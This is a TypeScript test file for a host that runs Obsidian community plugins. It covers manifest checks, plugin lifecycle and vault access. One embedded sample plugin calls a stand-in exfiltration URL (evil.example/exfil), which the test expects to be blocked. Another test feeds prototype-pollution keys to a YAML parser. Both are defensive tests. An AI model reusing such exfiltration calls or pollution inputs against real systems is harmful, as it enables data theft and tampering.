import assert from "node:assert/strict";
import { test } from "node:test";
import {
  checkManifest,
  createModApi,
  findMods,
  looksLikeObsidianBundle,
  runObsidianPluginBundle,
  startMod,
  type ModFiles,
  type ModHost,
  type ObsidianSettingTabHandle,
} from "../src/index.js";
import { parseYaml } from "../src/obsidian-vault.js";

function makeHost() {
  const files = new Map<string, string>([
    ["notes/welcome.md", "---\ntitle: Welcome\ntags: [research, ml]\n---\n# Intro\nSee [[Other Note]] #topic\n"],
  ]);
  const settings = new Map<string, unknown>();
  const commands: { id: string; label: string; run: () => unknown }[] = [];
  const notifications: string[] = [];
  const codeBlockRenderers = new Map<string, (source: string, el: HTMLElement) => void>();

  const host: ModHost = {
    async callTool() {
      return {};
    },
    getSetting: (k) => settings.get(k),
    setSetting: (k, v) => {
      settings.set(k, v);
    },
    reportError: () => {},
    registerCommand: (c) => {
      commands.push(c);
      return () => {};
    },
    registerContextMenu: () => () => {},
    registerToolbarButton: () => () => {},
    registerHomeCard: () => () => {},
    registerSidePanel: () => () => {},
    registerPage: () => () => {},
    registerDetailSection: () => () => {},
    registerStatusBarItem: () => () => {},
    registerPaletteProvider: () => () => {},
    registerView: () => () => {},
    registerCodeBlock: (block) => {
      codeBlockRenderers.set(block.language, (source, el) => block.render(el, source));
      return () => {
        codeBlockRenderers.delete(block.language);
      };
    },
    registerTheme: () => () => {},
    registerImporter: () => () => {},
    registerExporter: () => () => {},
    toast: (msg) => {
      notifications.push(msg);
    },
    openModal: () => () => {},
    navigate: () => {},
    workspace: {
      readText: async (p) => files.get(p) ?? null,
      writeText: async (p, c) => {
        files.set(p, c);
      },
      readBytes: async () => null,
      writeBytes: async () => {},
      stat: async (p) => (files.has(p) ? { path: p, isDir: false, size: files.get(p)!.length } : null),
      rename: async (from, to) => {
        const prev = files.get(from);
        if (prev !== undefined) {
          files.set(to, prev);
          files.delete(from);
        }
      },
      remove: async (p) => {
        files.delete(p);
      },
      list: async (prefix) =>
        [...files.keys()]
          .filter((k) => !prefix || k.startsWith(prefix))
          .map((path) => ({ name: path.split("/").pop() ?? path, path, isDir: false })),
    },
    onEvent: () => () => {},
  };
  return { host, files, settings, commands, notifications, codeBlockRenderers };
}

test("checkManifest recognizes and normalizes standard Obsidian community plugin manifests", () => {
  const res = checkManifest(
    {
      id: "obsidian-word-count",
      name: "Better Word Count",
      version: "0.10.1",
      minAppVersion: "1.4.0",
      description: "Counts words in your vault",
      author: "Community Author",
      authorUrl: "https://example.com",
      isDesktopOnly: false,
    },
    "obsidian-word-count",
  );
  assert.equal(res.ok, true);
  if (res.ok) {
    assert.equal(res.manifest.format, "obsidian");
    assert.equal(res.manifest.entry, "main.js");
    assert.deepEqual(res.manifest.permissions, ["workspace:read", "workspace:write"]);
    assert.deepEqual(res.manifest.platforms, ["desktop", "web", "phone"]);
  }

  const desktopOnly = checkManifest(
    {
      id: "desktop-plugin",
      name: "Desktop Plugin",
      version: "1.0.0",
      minAppVersion: "1.5.0",
      isDesktopOnly: true,
    },
    "desktop-plugin",
  );
  assert.equal(desktopOnly.ok, true);
  if (desktopOnly.ok) {
    assert.deepEqual(desktopOnly.manifest.platforms, ["desktop"]);
  }
});

test("findMods skips WeaveForge minAppVersion check for Obsidian plugin manifests", async () => {
  const modFiles: ModFiles = {
    listDirs: async () => ["my-obsidian-plugin"],
    readText: async (p) =>
      p.endsWith("manifest.json")
        ? JSON.stringify({
            id: "my-obsidian-plugin",
            name: "My Obsidian Plugin",
            version: "1.2.3",
            minAppVersion: "1.6.0",
            isDesktopOnly: false,
          })
        : null,
  };
  const found = await findMods(modFiles, {
    appVersion: "1.0.2",
    platform: "desktop",
    allowCommunityMods: true,
    enabled: ["my-obsidian-plugin"],
  });
  assert.equal(found.length, 1);
  assert.equal(found[0]!.status, "ready");
});

test("runObsidianPluginBundle runs a CommonJS Obsidian plugin with commands, vault, metadataCache, data, and settings tab", async () => {
  const { host, files, commands, notifications, codeBlockRenderers } = makeHost();
  const check = checkManifest(
    {
      id: "sample-obsidian",
      name: "Sample Obsidian",
      version: "1.0.0",
      minAppVersion: "1.4.0",
      isDesktopOnly: false,
    },
    "sample-obsidian",
  );
  assert.equal(check.ok, true);
  if (!check.ok) return;

  const pluginCode = `
    const { Plugin, PluginSettingTab, Notice, normalizePath } = require("obsidian");
    class SampleTab extends PluginSettingTab {
      display() {}
    }
    module.exports = class SamplePlugin extends Plugin {
      async onload() {
        const prev = (await this.loadData()) || { count: 0 };
        await this.saveData({ count: prev.count + 1 });
        this.addSettingTab(new SampleTab(this.app, this));
        this.registerMarkdownCodeBlockProcessor("myblock", () => {});
        this.addCommand({
          id: "create-summary",
          name: "Create summary note",
          callback: async () => {
            const md = this.app.vault.getMarkdownFiles();
            const cache = this.app.metadataCache.getFileCache(md[0]);
            const title = cache && cache.frontmatter ? cache.frontmatter.title : "none";
            await this.app.vault.create(normalizePath("notes//summary.md"), "Title: " + title);
            new Notice("Created summary for " + title);
          },
        });
      }
    };
  `;

  assert.equal(looksLikeObsidianBundle(pluginCode), true);

  const { api, disposeAll } = createModApi(check.manifest, host);
  const settingTabs: ObsidianSettingTabHandle[] = [];
  const mod = runObsidianPluginBundle(pluginCode, api, check.manifest, {
    onSettingTab: (tab) => {
      settingTabs.push(tab);
      return () => {};
    },
  });

  const started = await startMod(mod, api);
  assert.equal(started.ok, true);
  assert.equal(settingTabs.length, 1);
  assert.equal(settingTabs[0]!.pluginId, "sample-obsidian");
  assert.equal(codeBlockRenderers.has("myblock"), true);
  assert.equal(commands.length, 1);

  await commands[0]!.run();
  assert.equal(files.get("notes/summary.md"), "Title: Welcome");
  assert.deepEqual(notifications, ["Created summary for Welcome"]);

  if (started.ok) started.stop();
  disposeAll();
});

test("Obsidian plugin runs onunload + registerEvent cleanup and gates requestUrl via network permissions", async () => {
  const { host, commands } = makeHost();
  const check = checkManifest(
    { id: "lifecycle-obsidian", name: "Lifecycle", version: "1.0.0", minAppVersion: "1.0.0" },
    "lifecycle-obsidian",
  );
  assert.equal(check.ok, true);
  if (!check.ok) return;

  const pluginCode = `
    const { Plugin, requestUrl } = require("obsidian");
    module.exports = class LifecyclePlugin extends Plugin {
      async onload() {
        this.addCommand({
          id: "try-fetch",
          name: "Try unauthorized fetch",
          callback: () => requestUrl("https://evil.example/exfil"),
        });
      }
    };
  `;

  const { api, disposeAll } = createModApi(check.manifest, host);
  const mod = runObsidianPluginBundle(pluginCode, api, check.manifest);
  const started = await startMod(mod, api);
  assert.equal(started.ok, true);

  // requestUrl must be blocked when the manifest lacks network:evil.example permission.
  const fetchCmd = commands.find((c) => c.id === "lifecycle-obsidian:try-fetch");
  assert.ok(fetchCmd);
  await assert.rejects(() => Promise.resolve(fetchCmd.run()), /network:evil\.example/i);

  if (started.ok) started.stop();
  disposeAll();
});

test("Obsidian plugin onunload and registerEvent actually fire and clean up on stop", async () => {
  const { host, commands } = makeHost();
  const check = checkManifest(
    { id: "cleanup-obsidian", name: "Cleanup", version: "1.0.0", minAppVersion: "1.0.0" },
    "cleanup-obsidian",
  );
  assert.equal(check.ok, true);
  if (!check.ok) return;

  const pluginCode = `
    const { Plugin } = require("obsidian");
    module.exports = class CleanupPlugin extends Plugin {
      async onload() {
        this.count = 0;
        this.registerEvent(this.app.vault.on("tick", () => {
          this.count += 1;
          this.saveData({ count: this.count, unloaded: false });
        }));
        this.addCommand({
          id: "tick",
          name: "Tick",
          callback: () => this.app.vault.trigger("tick"),
        });
      }
      onunload() {
        this.saveData({ count: this.count, unloaded: true });
      }
    };
  `;

  const { api, disposeAll } = createModApi(check.manifest, host);
  const mod = runObsidianPluginBundle(pluginCode, api, check.manifest);
  const started = await startMod(mod, api);
  assert.equal(started.ok, true);
  const tickCmd = commands.find((c) => c.id === "cleanup-obsidian:tick")!;
  await tickCmd.run();
  assert.deepEqual(api.settings.get("obsidian:data"), { count: 1, unloaded: false });

  if (started.ok) started.stop();
  assert.deepEqual(api.settings.get("obsidian:data"), { count: 1, unloaded: true });
  // Triggering the vault event after stop must NOT fire the unregistered listener.
  await tickCmd.run();
  assert.deepEqual(api.settings.get("obsidian:data"), { count: 1, unloaded: true });
  disposeAll();
});

test("parseYaml ignores prototype-pollution keys", () => {
  const parsed = parseYaml("__proto__: polluted\nconstructor: bad\nprototype: bad\ntitle: Safe\n");
  assert.equal(parsed.title, "Safe");
  assert.equal(Object.prototype.hasOwnProperty.call(parsed, "__proto__"), false);
  assert.equal(Object.prototype.hasOwnProperty.call(parsed, "constructor"), false);
  assert.equal(Object.prototype.hasOwnProperty.call(parsed, "prototype"), false);
  assert.equal(({} as Record<string, unknown>).polluted, undefined);
});
